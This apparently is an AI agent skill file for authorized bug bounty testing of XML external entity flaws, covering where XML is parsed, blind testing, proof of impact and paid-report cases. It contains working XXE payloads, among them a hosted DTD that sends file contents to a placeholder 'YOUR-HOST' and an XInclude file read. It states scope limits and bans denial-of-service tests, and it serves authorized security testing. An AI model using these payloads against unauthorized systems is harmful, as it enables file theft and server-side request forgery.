---
name: bugbounty-xxe
description: >
  XXE testing for authorized targets. Use when an app parses XML, SVG, DOCX or SOAP: external entities, blind XXE, XInclude, and XXE to file read or SSRF.
---

# Bug bounty: XML external entities

## Scope rule

Test only targets the user is authorized to test. Read the program's rules first. If scope is unclear, ask
before sending traffic. Use the user's own test accounts, read the least data that proves impact, and do not
run denial-of-service or destructive tests.

## XXE

### What to look for

- **XML in requests.** Any body with an `<?xml` prolog deserves a test (Playbook 1 p.175; Playbook 2 p.232). Encoded XML counts: base64 of `<?xml` starts `PD94bWw` `(general knowledge)`. Note: Bootcamp p.276 prints this as `LD94bWw`, which is wrong.
- **SAML and SOAP**, both XML-based (Bootcamp p.274, p.277).
- **Uploads that contain XML:** SVG, DOCX, PPTX, XLSX, GPX, RSS (Bootcamp p.276-277). Upload and import features are worth mapping for XXE early (Hackerish p.83). Note: Bootcamp says all GIF, PNG and JPEG metadata is XML. Only the optional XMP block is.
- **JSON or form endpoints that may also accept XML.** Change `Content-Type` to `application/xml` or `text/xml` and send an equivalent body (Bootcamp p.277).
- **Values the server inserts into XML**, which calls for XInclude (Bootcamp p.277, p.280).
- **APIs** that accept XML (Bootcamp p.393).
- **Input placed inside XML without entities** is a separate bug; see XML tag injection in `bugbounty-other-injection`.

### How to test

1. **Are entities expanded?** Define an internal entity and use it in a field that is echoed back:

   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE r [ <!ENTITY t "xxe-test-7391"> ]>
   <r>&t;</r>
   ```

   (Bootcamp p.274). Note: the test on p.277 adds `SYSTEM` before a plain string, which makes the parser look for a file of that name. Leave `SYSTEM` out here.
2. **Are external entities loaded?** Change the declaration to `<!ENTITY t SYSTEM "file:///etc/hostname">` (Bootcamp p.277). If `SYSTEM` is filtered, try `PUBLIC "x" "file:///etc/hostname"` (Bootcamp p.278).
3. **Place the entity in every node in turn.** Only some fields are reflected (Playbook 1 p.177; Playbook 2 p.234-235).
4. **Nothing reflected? Test blind.** Point the entity at your listener, on port 80 or 443 first because egress filters often allow only those (Bootcamp p.278).
5. **Regular entities blocked? Use a parameter entity**, which is resolved inside the DTD itself:

   ```xml
   <!DOCTYPE r [ <!ENTITY % x SYSTEM "http://YOUR-HOST/a.dtd"> %x; ]>
   ```

   (Bootcamp p.283).
6. **You control only one value? Use XInclude:**

   ```xml
   <x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></x>
   ```

   (Bootcamp p.280).
7. **Files.** In an SVG, add the DOCTYPE and place `&t;` in a `<text>` element, then view the rendered image (Bootcamp p.279). For office files, unzip, edit `word/document.xml`, `ppt/presentation.xml` or `xl/workbook.xml`, and re-zip from inside the folder (Bootcamp p.279-280). Use a callback here, since output is rarely visible `(general knowledge)`.

Upload parsers often lack the protection applied to normal endpoints, so a safe API does not clear the upload path (Bootcamp p.279).

### Reading data when blind

An external entity cannot normally be nested in another, and parameter entities cannot be used inside declarations in an inline DTD. Hosting the DTD yourself avoids both limits (Bootcamp p.282-283).

- **Callback.** Your hosted DTD reads a file into `%file;` and builds a second entity whose URL contains it:

  ```xml
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://YOUR-HOST/?d=%file;'>">
  %wrap;
  %send;
  ```

  Newlines break the URL, so this suits one-line files (Bootcamp p.283). `/etc/hostname` is ideal and harmless.
- **Error message.** Use the same structure, but point the second entity at a path that does not exist, so the parser error prints the content (Bootcamp p.283-284). This needs verbose errors, plus outbound access to fetch your DTD.
- **Special characters.** On PHP, `php://filter/convert.base64-encode/resource=...` makes the content URL-safe (Bootcamp p.285).
- **CDATA wrapping** is also described (Bootcamp p.285). Note: the printed example lacks `SYSTEM` in the final entity. CDATA mainly helps when content is reflected in the document, not in a URL.
- **FTP** can avoid some HTTP length and character limits (Bootcamp p.286). Note: newer Java versions reject newlines in FTP URLs.

### Proving impact

- `/etc/hostname`, or the first lines of `/etc/passwd`, proves file read. Bootcamp also suggests `/etc/shadow` and `.bash_history` (p.278, p.286). Skip both, since they hold secrets and add nothing to the proof.
- For SSRF, request one internal URL and show a difference between an open and a closed port (Bootcamp p.281). Cloud metadata rules are in `bugbounty-ssrf`.
- **Never send nested entity expansion ("billion laughs").** It is denial of service, and Bootcamp says not to use it on live targets (p.284).
- **Never point an entity at `/dev/random`.** WSTG p.290 lists it as a test, but says it can crash the server.
- **PHP `expect://`** turns XXE into command execution (Upload Sheet p.4 shows it in an SVG). It needs an extension that is not enabled by default (WSTG p.307), so it rarely works. Ask before trying it.
- Check the raw response, because browsers may hide returned content (Bootcamp p.281).

## Paid report patterns

| Entry point | What happened | Case |
|---|---|---|
| Developer XML upload | File content appeared later, in search results rather than in the upload reply | Google Toolbar gallery, $10,000 (pp.232-233) |
| `.docx` on a careers page | Unzip, add the payload to an inner XML file, zip again. The call came back after a long wait | Facebook, $6,300 (pp.233-237) |
| `.gpx` track | Took a real file from the site and put the entity inside `<name>` | Wikiloc (pp.237-241) |

(Real-World, pages in the table)

- **Keep the real structure.** Start from a file the site itself exports and change one value, so validation still passes. (Real-World pp.237-241)
- **Order of proof:** a callback first, because a failed local read proves nothing. Then a harmless one-line file such as `/etc/issue`. (Real-World pp.236, 238-239) Files with several lines often break the URL. `(general knowledge)`
- **Keep the listener on for hours**, and use a unique path per upload. (Waiting: Real-World p.235)
- **"A person clicked your link."** Facebook first rejected the report with this. Answer with the server's IP address and user agent, the DTD request followed by the second request, and a video. (Case: Real-World pp.236-237; evidence list `(general knowledge)`)

### False positives

- Internal entities expand but external ones do not: not XXE by itself `(general knowledge)`.
- DNS callback only: the parser may resolve names while HTTP is blocked. Report as limited, or find an error-based route `(general knowledge)`.
- The callback came from your browser opening the SVG. Check the source IP `(general knowledge)`.
- Many current parsers disable external entities by default, so a silent result often means the endpoint is safe `(general knowledge)`.

### In source code

- **Java:** look at `DocumentBuilderFactory`, `SAXParserFactory`, `XMLInputFactory`, `TransformerFactory`, `SchemaFactory`, `SAXReader` and `SAXBuilder`, then check whether DOCTYPE and external entities are turned off (WSTG p.292). Apache POI before 3.10.1 is a known weak office parser; the JAR filename gives the version (WSTG p.293).
- **PHP:** Note: the "secure" sample in Attacking PHP p.14 passes `LIBXML_NOENT | LIBXML_DTDLOAD`. Those flags switch entity substitution and DTD loading on, so finding them near user input is a lead, not a fix. `libxml_disable_entity_loader()` is deprecated since PHP 8.0.

## Chains

- **XXE to SSRF** to internal services or metadata (Bootcamp p.281).
- **XXE to source code**, which may reveal deserialization calls or secrets that sign cookies `(general knowledge)`.

## Citations

Page numbers are PDF pages. Lines marked `Note:` or `(general knowledge)` do not come from a source.
Payloads were not run against a live app, so verify them.

- Bootcamp = Bug Bounty Bootcamp (Vickie Li)
- Playbook 1 = Bug Bounty Playbook 1 (Ghostlulz)
- Playbook 2 = Bug Bounty Playbook 2 (Ghostlulz)
- Hackerish
- WSTG = OWASP Web Security Testing Guide 4.2 (CC BY-SA)
- Attacking PHP
- Upload Sheet = File Upload Cheatsheet
- Real-World = Real-World Bug Hunting (Peter Yaworski), 458-page PDF

## Related skills

`bugbounty-sql-injection`, `bugbounty-ssrf`, `bugbounty-rce`, `bugbounty-ssti`, `bugbounty-path-traversal`, `bugbounty-file-upload`, `bugbounty-deserialization`, `bugbounty-request-smuggling`, `bugbounty-http-headers`, `bugbounty-parser-waf`, `bugbounty-other-injection`
